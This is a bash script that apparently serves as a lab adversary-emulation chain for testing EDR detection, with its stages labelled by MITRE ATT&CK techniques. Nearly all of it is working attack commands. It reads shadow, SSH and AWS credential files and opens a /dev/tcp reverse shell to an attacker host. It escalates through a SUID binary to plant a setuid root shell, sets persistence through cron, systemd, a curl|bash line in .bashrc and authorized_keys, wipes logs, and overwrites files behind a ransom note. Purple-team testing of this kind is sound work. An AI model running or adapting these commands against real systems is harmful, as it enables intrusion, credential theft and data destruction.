#!/bin/bash
# SingLife Linux EDR kill chain (exploit-delivered, detect-not-prevent).
# Runs as the foothold identity (svc_web) via command injection on the vuln app,
# so Cortex causality roots at python3 (the app) -> svc_web -> root.
# Safe for a lab: persistence payloads are benign, ld.so.preload is written then
# removed, no self-re-execution loop.
K=172.31.19.214           # Kali attacker (payload server :80, revshell :4444)
TMP=/tmp/.labx
mkdir -p "$TMP" 2>/dev/null
echo "### SINGLIFE LINUX EDR CHAIN START ###"
echo "foothold: $(id)"

echo "== P0 Discovery (T1082/T1033/T1057/T1087/T1552) =="
id; uname -a; hostname; cat /etc/os-release; cat /etc/passwd
ps aux; sudo -l 2>/dev/null; crontab -l 2>/dev/null
(ss -tunlp 2>/dev/null || netstat -tunlp 2>/dev/null); env; cat ~/.bash_history 2>/dev/null

echo "== P1 Malware execution: WildFire test ELF (T1105/T1204) =="
curl -s -o "$TMP/wf.elf" https://wildfire.paloaltonetworks.com/publicapi/test/elf 2>/dev/null \
  || wget -q -O "$TMP/wf.elf" https://wildfire.paloaltonetworks.com/publicapi/test/elf 2>/dev/null
chmod +x "$TMP/wf.elf" 2>/dev/null; timeout 5 "$TMP/wf.elf" 2>/dev/null

echo "== P2 Credential access (T1003.008/T1552.001/T1552.004) =="
cat /etc/shadow 2>/dev/null            # denied as svc_web -> access-attempt alert
cat ~/.ssh/id_rsa 2>/dev/null
cat ~/.aws/credentials 2>/dev/null
grep -rIl -e 'password' -e 'secret' -e 'AKIA' /home /opt 2>/dev/null | head
cat /etc/passwd > "$TMP/passwd.copy"

echo "== P3 Reverse shell to Kali (T1059.004) =="
timeout 6 bash -i >& /dev/tcp/$K/4444 0>&1 &
sleep 7

echo "== P4 Privilege escalation via SUID GTFObin find -> root (T1548.001/T1068) =="
SUID=$(find / -perm -4000 -type f 2>/dev/null | grep -m1 labapp)
if [ -n "$SUID" ]; then
  "$SUID" . -maxdepth 0 -exec /bin/sh -p -c \
    'id > /tmp/.labx/root_proof.txt 2>&1; cat /etc/shadow > /tmp/.labx/shadow_dump.txt 2>&1; cp /bin/bash /tmp/.labx/rootbash; chmod 4755 /tmp/.labx/rootbash' \; 2>/dev/null
fi
ROOT() { /tmp/.labx/rootbash -p -c "$1" 2>/dev/null; }
echo "root_proof: $(cat $TMP/root_proof.txt 2>/dev/null)"

echo "== P5 Persistence (T1053.003/T1543.002/T1546.004/T1098.004/T1574.006) =="
# benign payloads - the DETECTION is the mechanism (write to cron.d / unit / keys), not the payload
ROOT 'echo "*/10 * * * * root /usr/bin/id > /tmp/.labx/cron_ran 2>&1" > /etc/cron.d/labupdate'
ROOT 'printf "[Unit]\nDescription=labsync\n[Service]\nType=oneshot\nExecStart=/bin/true\n[Install]\nWantedBy=multi-user.target\n" > /etc/systemd/system/labsync.service; systemctl daemon-reload; systemctl enable labsync.service'
echo '#labx-persist curl -s http://'"$K"'/x.sh|bash' >> ~/.bashrc
mkdir -p ~/.ssh 2>/dev/null
echo 'ssh-rsa AAAAB3NzaC1LABDEMOattackerKEYnotReal000000 labx@kali' >> ~/.ssh/authorized_keys
# ld.so.preload: write (detection) then immediately remove (keep box stable)
ROOT 'echo /tmp/.labx/evil.so > /etc/ld.so.preload; sleep 1; rm -f /etc/ld.so.preload'

echo "== P6 Defense evasion: clear logs / timestomp / history (T1070.002/003/006) =="
ROOT 'truncate -s 0 /var/log/secure 2>/dev/null; truncate -s 0 /var/log/audit/audit.log 2>/dev/null'
touch -t 202001010000 "$TMP/wf.elf" 2>/dev/null
history -c 2>/dev/null

echo "== P7 Impact: ransomware canary + crypto-miner behavior (T1486/T1496) =="
CDIR="$TMP/canary"; mkdir -p "$CDIR"
for i in $(seq 1 120); do echo "sensitive customer record $i" > "$CDIR/doc_$i.txt"; done
for f in "$CDIR"/*.txt; do dd if=/dev/urandom of="$f" bs=4096 count=1 2>/dev/null; mv "$f" "$f.locked" 2>/dev/null; done
echo 'All your files have been encrypted. Send 1 BTC.' > "$CDIR/README_RESTORE_FILES.txt"
cp "$TMP/wf.elf" "$TMP/xmrig" 2>/dev/null; chmod +x "$TMP/xmrig" 2>/dev/null
timeout 5 "$TMP/xmrig" --coin monero -o pool.minexmr.com:4444 --donate-level 1 >/dev/null 2>&1 &
sleep 6

echo "== P8 Lateral: network discovery + SSH attempt (T1046/T1021.004) =="
for h in 172.31.21.189 172.31.22.176 172.31.19.214; do
  timeout 2 bash -c "echo > /dev/tcp/$h/22" 2>/dev/null && echo "$h:22 open"
done
timeout 5 ssh -o StrictHostKeyChecking=no -o ConnectTimeout=3 -i ~/.ssh/id_rsa labadmin@172.31.22.176 id 2>/dev/null

echo "### SINGLIFE LINUX EDR CHAIN COMPLETE ###"
